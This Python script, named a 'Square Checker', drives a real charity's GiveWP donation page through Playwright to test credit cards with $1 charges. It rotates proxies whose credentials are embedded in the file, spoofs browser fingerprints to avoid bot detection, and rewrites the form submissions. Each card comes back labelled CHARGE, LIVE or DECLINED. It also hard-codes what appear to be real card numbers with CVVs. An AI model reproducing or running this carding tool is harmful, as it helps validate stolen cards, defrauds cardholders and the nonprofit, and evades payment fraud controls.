#!/usr/bin/env python3
# ============================================================
#  test_square.py — Square Checker (standalone, fast, step-by-step)
# ============================================================

import asyncio
import os
import re
import sys
import time
import json

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

sys.stdout.reconfigure(line_buffering=True)

# ==================== Config ====================
SQUARE_URL = "https://www.andrewscenter.com/donate/"

PROXIES = [
    "175.29.135.7:5433:5K05CT880J2D:VE1MSDRGFDZB",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "ca.stealthtunnel.net:6060:o0i6f039le1bozi:62B358D4-5ED7-E14C-A931-1D1381A738E6",
    "34.43.46.91:443:kdkayekb:4jfl88kr05ci",
    "103.204.108.142:12345:naveed:Qwerty_123ABC",
]

# ==================== Proxy ====================
def parse_proxy(s):
    p = s.split(":")
    if len(p) == 4:
        return {"host": p[0], "port": p[1], "user": p[2], "pass": p[3]}
    return None

_proxy_cycle = 0
_dead_proxies = set()

def get_next_proxy():
    global _proxy_cycle
    if not PROXIES:
        return None
    if len(_dead_proxies) >= len(PROXIES):
        _dead_proxies.clear()
    while True:
        proxy_str = PROXIES[_proxy_cycle % len(PROXIES)]
        _proxy_cycle += 1
        if proxy_str in _dead_proxies:
            continue
        return parse_proxy(proxy_str)

def mark_proxy_dead(proxy_str):
    if proxy_str:
        _dead_proxies.add(proxy_str)
        print(f"[!] Marked proxy as dead: {proxy_str.split(':')[0]}", flush=True)


# ==================== Square Checker ====================
class GiveWPSquareChecker:
    def __init__(self, target_url, timeout=180, headless=True, proxy=None, debug=True):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.proxy = proxy
        self.debug = debug
        self.ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

    def _log(self, msg):
        if self.debug:
            print(f"[SQ] {msg}", flush=True)

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="wafabro657@gmail.com", first_name="Brop", last_name="Wafa",
                             address1="W23 W 236th Ave", address2="Kensington Gardens",
                             city="Schneider", state="CA", zip_code="90011", amount="1"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}/{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        proxy_args = []
        proxy_cfg = None
        if self.proxy:
            proxy_args = [f"--proxy-server=http://{self.proxy['host']}:{self.proxy['port']}"]
            proxy_cfg = {
                "server": f"http://{self.proxy['host']}:{self.proxy['port']}",
                "username": self.proxy["user"],
                "password": self.proxy["pass"],
            }

        # كل بطاقة بتبدأ بمتصفح جديد (لا يتم إعادة الاستخدام)
        async with async_playwright() as pw:
            if ws_endpoint:
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                launch_args = [
                    "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                    "--disable-gpu", "--disable-software-rasterizer", "--disable-extensions",
                    "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ] + proxy_args
                browser = await pw.chromium.launch(headless=self.headless, args=launch_args)
            try:
                ctx_kwargs = dict(
                    user_agent=self.ua, viewport={"width": 540, "height": 1170},
                    locale="en-US", timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                if proxy_cfg:
                    ctx_kwargs["proxy"] = proxy_cfg
                ctx = await browser.new_context(**ctx_kwargs)
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)
                page = await ctx.new_page()
                captured = {"nonce": None}
                response_data = {"checkout_response": None}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m: captured["nonce"] = m.group(1)
                        except Exception: pass

                async def on_response(resp):
                    try:
                        if "givewp-route=donate" in resp.url:
                            response_data["checkout_response"] = await resp.text()
                    except Exception: pass

                async def intercept_donate(route):
                    request = route.request
                    if "givewp-route=donate" in request.url and request.method == "POST":
                        pd = request.post_data or ""
                        mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                        mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                        mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                        mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                        if mod != pd:
                            await route.continue_(post_data=mod)
                        else:
                            await route.continue_()
                    else:
                        await route.continue_()

                page.on("request", on_request)
                page.on("response", on_response)
                await ctx.route("**/*givewp-route=donate*", intercept_donate)

                await ctx.clear_cookies()
                # انتظار تحميل الصفحة الأولى
                await page.goto(self.target_url, wait_until="domcontentloaded", timeout=60_000)
                await page.wait_for_timeout(1500)
                await page.reload(wait_until="domcontentloaded", timeout=60_000)
                await page.wait_for_timeout(1500)

                # انتظار ظهور الفورم داخل iframe
                give_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = f.url or ""
                        if "givewp-route=donation-form-view" in fu and "form-id=1720" in fu:
                            give_frame = f; break
                    if give_frame: break
                    await page.wait_for_timeout(300)
                if not give_frame:
                    for f in page.frames:
                        if "givewp-route=donation-form-view" in (f.url or ""):
                            give_frame = f; break
                if not give_frame:
                    return {"ok": False, "status": "ERROR", "message": "GiveWP iframe not found"}

                # ============================================================
                # STEP 1: One Time + amount
                # ============================================================
                one_time_clicked = False
                for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                            'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                            'li:has-text("One Time")', '[data-value="one-time"]', 'input[value="one-time"]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(timeout=5000); one_time_clicked = True; break
                    except Exception: continue
                if not one_time_clicked:
                    try:
                        await give_frame.evaluate("""() => {
                            const all = document.querySelectorAll('*');
                            for (const el of all) {
                                const txt = (el.innerText || '').trim();
                                if (txt === 'One Time' && el.children.length === 0) { el.click(); return true; }
                            }
                            return false;
                        }""")
                    except Exception: pass
                await give_frame.wait_for_timeout(500)

                for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click(); await give_frame.wait_for_timeout(80)
                            await loc.fill(""); await give_frame.wait_for_timeout(80)
                            await loc.type(amount, delay=25)
                            await give_frame.wait_for_timeout(300); break
                    except Exception: continue

                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button:has-text("Donate now")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=15000); break
                    except Exception: continue

                # ============================================================
                # STEP 2: Personal info
                # ============================================================
                for i in range(20):
                    await give_frame.wait_for_timeout(400)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible') && !s.className.includes('--start')) {
                                    if (s.querySelector('input[name="firstName"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass

                for sel, val in [('input[name="firstName"]', first_name),
                                 ('input[name="lastName"]', last_name),
                                 ('input[name="email"]', email)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(50)
                            await loc.fill(""); await loc.type(val, delay=20)
                    except Exception: pass
                await give_frame.wait_for_timeout(500)

                for sel in ['button[type="submit"]:has-text("Continue")',
                            'button:has-text("Continue")', 'button[type="submit"]']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=15000); break
                    except Exception: continue

                # ============================================================
                # STEP 3: Address
                # ============================================================
                for i in range(20):
                    await give_frame.wait_for_timeout(400)
                    try:
                        v = await give_frame.evaluate("""() => {
                            const steps = document.querySelectorAll('.givewp-donation-form__step');
                            for (const s of steps) {
                                if (s.className.includes('--visible')) {
                                    if (s.querySelector('input[name="address1"]')) return true;
                                }
                            }
                            return false;
                        }""")
                        if v: break
                    except Exception: pass
                await give_frame.wait_for_timeout(800)

                try: await give_frame.select_option('select[name="country"]', "US", timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(700)
                for sel, val in [('input[name="address1"]', address1),
                                 ('input[name="address2"]', address2),
                                 ('input[name="city"]', city),
                                 ('input[name="zip"]', zip_code)]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click(); await give_frame.wait_for_timeout(50)
                            await loc.fill(""); await loc.type(val, delay=20)
                    except Exception: pass
                for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                    try:
                        s = give_frame.locator(sel).first
                        if await s.count() > 0:
                            await s.select_option(state, timeout=5000); break
                    except Exception: continue
                await give_frame.wait_for_timeout(500)
                try: await give_frame.check('input#square', timeout=5000)
                except Exception: pass
                await give_frame.wait_for_timeout(1000)

                # ============================================================
                # STEP 4: Card
                # ============================================================
                card_frame = None
                for _ in range(30):
                    for f in give_frame.child_frames:
                        if "single-card-" in (f.name or "") or "single-card-element" in (f.url or ""):
                            card_frame = f; break
                    if card_frame: break
                    await give_frame.wait_for_timeout(300)
                if not card_frame:
                    return {"ok": False, "status": "ERROR", "message": "card iframe not found"}

                async def type_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click(); await card_frame.wait_for_timeout(120)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await card_frame.wait_for_timeout(80)
                                await page.keyboard.type(value, delay=25)
                                await card_frame.wait_for_timeout(150)
                                await page.keyboard.press("Tab")
                                await card_frame.wait_for_timeout(250)
                                return True
                        except Exception: continue
                    return False

                await type_card(['#cardNumber', 'input[name="cardNumber"]'], card_number)
                await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
                await type_card(['#cvv', 'input[name="cvv"]'], cvv)

                await card_frame.wait_for_timeout(500)
                for sel in ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                            'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                            'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]']:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0 and await loc.is_visible():
                            await loc.click(); await card_frame.wait_for_timeout(120)
                            await page.keyboard.type(zip_code, delay=25)
                            await card_frame.wait_for_timeout(150)
                            await page.keyboard.press("Tab"); break
                    except Exception: continue

                for i in range(20):
                    await give_frame.wait_for_timeout(400)
                    if captured["nonce"]: break
                    try:
                        val = await give_frame.evaluate("""() => {
                            const inputs = document.querySelectorAll('input');
                            for (const inp of inputs) {
                                if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                            }
                            return null;
                        }""")
                        if val: captured["nonce"] = val; break
                    except Exception: pass
                await give_frame.wait_for_timeout(500)

                # ============================================================
                # STEP 5: Submit
                # ============================================================
                submitted = False
                for sel in ['button[type="submit"]:has-text("Donate now")',
                            'button[type="submit"]', 'button:has-text("Donate now")']:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0 and await btn.is_enabled():
                            await btn.click(timeout=15000); submitted = True; break
                    except Exception: continue
                if not submitted:
                    return {"ok": False, "status": "ERROR", "message": "submit button not found"}

                for i in range(60):
                    await page.wait_for_timeout(1000)
                    if response_data["checkout_response"]: break

                if response_data["checkout_response"]:
                    try:
                        j = json.loads(response_data["checkout_response"])
                        if j.get("type") == "redirect":
                            rurl = str(j.get("data", {}).get("redirectUrl", ""))
                            if "confirmation-receipt" in rurl:
                                rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                                return {"ok": True, "status": "CHARGE",
                                        "message": f"CHARGE 1.00$ (receipt: {rid})",
                                        "error_code": None, "nonce": captured["nonce"],
                                        "redirect_url": rurl}
                            return {"ok": False, "status": "DECLINED",
                                    "message": f"redirect (not receipt): {rurl[:100]}",
                                    "nonce": captured["nonce"]}
                        success = j.get("success", False)
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    return {"ok": True, "status": "LIVE",
                                            "message": "INSUFFICIENT_FUNDS",
                                            "error_code": ic, "detail": msg,
                                            "nonce": captured["nonce"]}
                                return {"ok": False, "status": "DECLINED", "message": ic,
                                        "error_code": ic, "detail": msg, "nonce": captured["nonce"]}
                        return {"ok": False, "status": "DECLINED",
                                "message": str(data)[:200] or "unknown",
                                "nonce": captured["nonce"]}
                    except Exception:
                        pass
                return {"ok": False, "status": "DECLINED", "message": "no response captured",
                        "nonce": captured["nonce"]}
            finally:
                await browser.close()

    async def check_card(self, ccx):
        t0 = time.time()
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}
        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR", "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        cn, em, ey, cv = (p.strip() for p in parts[:4])
        try:
            result = await self._submit_async(cn, em, ey, cv)
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}", "card": ccx,
                    "elapsed": round(time.time() - t0, 2)}
        result["card"] = ccx
        result["elapsed"] = round(time.time() - t0, 2)
        return result


async def check_square_card_with_retry(card_full, retries=3):
    last_result = None
    for attempt in range(retries):
        proxy = get_next_proxy()
        print(f"\n[Attempt {attempt+1}/{retries}] Proxy: {proxy['host'] if proxy else 'none'}", flush=True)
        try:
            gw = GiveWPSquareChecker(SQUARE_URL, headless=True, proxy=proxy)
            result = await gw.check_card(card_full)
            last_result = result
            status = result.get("status", "ERROR")
            msg = result.get("message", "")
            print(f"[Result] status={status}, msg={msg[:80]}", flush=True)
            if status == "ERROR" and any(k in msg.lower() for k in [
                "proxy", "timeout", "timed out", "connection", "econnrefused", "net::err"
            ]):
                print(f"[!] Proxy failed, retrying with next proxy...", flush=True)
                if proxy:
                    mark_proxy_dead(f"{proxy['host']}:{proxy['port']}:{proxy['user']}:{proxy['pass']}")
                continue
            return result
        except Exception as e:
            print(f"[!] Exception: {str(e)[:80]}", flush=True)
            last_result = {"status": "ERROR", "message": str(e)[:150]}
            continue
    return last_result


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689",
    ]
    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_square_card_with_retry(card)
        print(f"\n[+] FINAL: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
